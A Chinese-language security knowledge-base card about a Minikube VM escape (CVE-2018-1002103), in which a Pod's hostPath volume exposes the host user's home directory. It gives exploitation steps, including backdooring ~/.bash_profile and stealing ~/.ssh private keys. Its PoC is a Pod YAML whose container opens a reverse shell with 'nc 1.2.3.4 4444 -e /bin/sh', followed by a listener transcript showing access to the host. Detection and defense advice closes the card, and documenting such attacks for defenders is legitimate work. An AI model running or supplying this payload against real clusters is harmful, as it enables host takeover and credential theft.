---
id: cloud-k8s-minikube-hostpath-host-home-mount-vm-escape
title: Minikube 虚拟机逃逸：VirtualBox/VMware Fusion/xHyve 驱动默认把宿主机用户主目录挂进 Minikube VM，Pod 用 hostPath 把 /Users 挂进容器直接读写宿主机文件
type: scenario
domain: cloud
path: cloud/k8s
technique: k8s-minikube-hostpath-host-home-mount-vm-escape
tags:
- kubernetes
- minikube
- hostpath
- container-escape
- vm-escape
- virtualbox
- vmware-fusion
- xhyve
- cve-2018-1002103
cve:
- CVE-2018-1002103
affected_versions: Minikube < 0.30.0（0.30.0 修复）
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1417
  verified_at: '2026-12-20T10:11:37+08:00'
  notes: 已对照原文与 img/01 挂载链示意图核对：VirtualBox/VMware Fusion/xHyve 默认挂载宿主机主目录、hostPath /Users/ 挂到 /host、后门 .bash_profile 与窃取私钥、受影响版本表述均一致；PoC 未复跑
url: /docs/cloud/k8s/cloud-k8s-minikube-hostpath-host-home-mount-vm-escape/
draft: false
kb_aliases:
- Minikube 虚拟机逃逸
- hostPath 挂载宿主机主目录
- Minikube hostPath /Users
- VirtualBox 共享目录逃逸
- Minikube VM escape
---

## 一句话结论

Minikube 的虚拟机驱动（VirtualBox、VMware Fusion、xHyve）默认会把宿主机用户的主目录挂载到 Minikube VM 的同一路径（如主机 `/Users/user` ↔ VM `/Users/user`）。攻击者一旦能在 Minikube 里创建 Pod（例如经 Dashboard 的 DNS 重绑定入口），就配置一个 `hostPath: /Users/`（或 `/`）的卷挂到容器 `/host`：容器内 `/host/Users/user` 就是宿主机用户的真实主目录，可直接后门 `~/.bash_profile` 或窃取 SSH 私钥——完成从 Minikube VM 到宿主机的「逃逸」并取得持久访问。

## 原理

- **驱动默认挂载**：Minikube 在 VirtualBox、VMware Fusion、xHyve 驱动下默认把宿主机用户主目录共享/挂载进 Minikube VM（macOS 主机即 `/Users` → VM 内 `/Users`）。挂载链：Host `/Users/user` ↔ Minikube VM `/Users/user` ↔ 攻击者容器 `/host/Users/user`。
- **hostPath 卷穿透**：Kubernetes Pod 可用 `hostPath` 卷把「Pod 所在节点」的目录挂进容器。在 Minikube 里「节点」就是 Minikube VM；把 VM 的 `/Users/` 挂进容器，等于把 VM 里挂载着的宿主机主目录挂进容器——VM 的隔离边界被共享目录绕过，且不需要 privileged。
- **逃逸后的动作**：容器内 `ls -lh /host/Users/user/` 能看到宿主机主目录（Applications、Desktop、Documents、Downloads、Library、Projects、VirtualBox VMs 等）；随后可把 `~/.bash_profile`（或 `.zshrc`）追加后门命令做持久化，或读取 `~/.ssh` 私钥/浏览器凭据以访问其他系统。
- **与 Dashboard 的关系**：逃逸的前提是「能创建 Pod」——本 CVE（CVE-2018-1002103）里由 Dashboard DNS 重绑定获得（见关联卡）；Dashboard 的 deployment 表单本身就支持填写 hostPath 卷。
- **修复逻辑**：0.30.0 的修复（`kubectl proxy` 暴露、Host 头校验、随机端口）封住的是「远程拿到创建 Pod 能力」的入口；驱动默认共享宿主机主目录不是该补丁的修复对象，但入口被封后该链无法远程走通。

## 触发条件

- Minikube < 0.30.0（或任何其它能拿到创建 Pod 能力的路径），driver 为 VirtualBox / VMware Fusion / xHyve（默认共享宿主机用户主目录）。
- 攻击者能向 Minikube 集群提交 Pod/Deployment（例如经 Dashboard `appdeploymentfromfile`）。
- 集群未用 PodSecurity/准入控制禁止 `hostPath` 卷。

## 利用步骤

1. 先取得创建 Pod 的能力：经 Minikube Dashboard 的 DNS 重绑定（CVE-2018-1002103 的另一半）或任何集群写权限。
2. 提交带 hostPath 卷的 Pod YAML：`volumes: [{name: host, hostPath: {path: /Users/, type: Directory}}]`，容器 `volumeMounts: [{name: host, mountPath: /host}]`，容器命令 `nc 1.2.3.4 4444 -e /bin/sh` 弹反向 shell。
3. `nc -lvp 4444` 监听并接收容器 shell。
4. 容器内 `ls -lh /host/Users/user/` 确认看到宿主机用户主目录。
5. 后门 `~/.bash_profile`（或 `.zshrc`）做持久化；或读取 `~/.ssh/id_rsa` 等私钥、浏览器/钥匙串凭据，获取对其他系统的访问。
6. 修复：升级 Minikube 0.30.0+ 并 `minikube addons disable dashboard`；排查/限制 hostPath。

## PoC

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: dns-rebind-rce-poc
spec:
  containers:
  - name: busybox
    image: busybox:1.29.2
    command: ["/bin/sh"]
    args: ["-c", "nc 1.2.3.4 4444 -e /bin/sh"]
    volumeMounts:
    - name: host
      mountPath: /host
  volumes:
  - name: host
    hostPath:
      path: /Users/
      type: Directory
```

```text
~# nc -lvp 4444
Listening on [0.0.0.0] (family 0, port 4444)
Connection from [4.3.2.1] port 4444 [tcp/*] accepted (family 2, sport 55593)
ls -lh /host/Users/user/
drwx------  1 1001  1001   96 Aug 27 10:04 Applications
drwx------  1 1001  1001  128 Sep 24 17:45 Desktop
drwx------  1 1001  1001  160 Aug  8 18:29 Documents
drwx------  1 1001  1001  1.2K Sep 29 17:14 Downloads
drwx------  1 1001  1001  1.9K Jun 12 11:16 Library
drwxr-xr-x  1 1001  1001  544 Sep 29 12:54 Projects
drwx------  1 1001  1001  128 May 27 21:46 VirtualBox VMs
...
```

## 变体与关联

- **通用 K8s 危险配置逃逸**：[[cloud-container-k8s-workload-config-escape]]（privileged/hostPath/hostPID 逃逸总览）、[[cloud-container-host-dir-bind-mount-etc-crontab-escape]]（误挂宿主机目录改 crontab）、[[cloud-k8s-mysql-loadfile-sa-token-kubectl-hostpath-escape]]（hostPath Pod 逃逸）。
- **同篇的入口卡**：[[cloud-k8s-cve-2018-1002103-minikube-dashboard-dns-rebinding-deploy-rce]]（Dashboard DNS 重绑定取 CSRF token 部署 Pod）。
- **其它入口**：[[cloud-k8s-dashboard-skip-login-cluster-admin-takeover]]。
- **变体**：hostPath 路径也可写 `/`（文章 curl 示例里即有 `path: /`）；平台不同时共享目录位置不同（macOS `/Users`、Linux `/home`）；其它共享目录机制（VirtualBox/VMware 共享文件夹、virtiofs、9p）同理。
- **边界**：没装上述驱动或关闭共享目录时链断；PodSecurity/准入禁止 hostPath 时失效；`type: Directory` 要求该路径在 VM 中存在；默认情况下这条链只是「VM 内到宿主机」的突破，仍需先拿到创建 Pod 的能力（如 Dashboard 重绑定）。

## 检测与防御

- **检测**：审计/监控出现带 `hostPath`（尤其 `/`、`/Users`、`/home`、`/root`、`/etc`）的 Pod；Minikube Dashboard 的 `appdeploymentfromfile` 创建请求；容器内出现对 `/host/...` 的访问；宿主机 `~/.bash_profile`/`.zshrc` 被改写、SSH 私钥被读。
- **防御**：升级 Minikube ≥ 0.30.0 并关闭 dashboard addon（`minikube addons disable dashboard`）；用 PodSecurity Admission/RBAC 禁止任意 hostPath；审慎使用虚拟机共享/挂载目录；宿主机开启文件完整性监控与凭据保护。
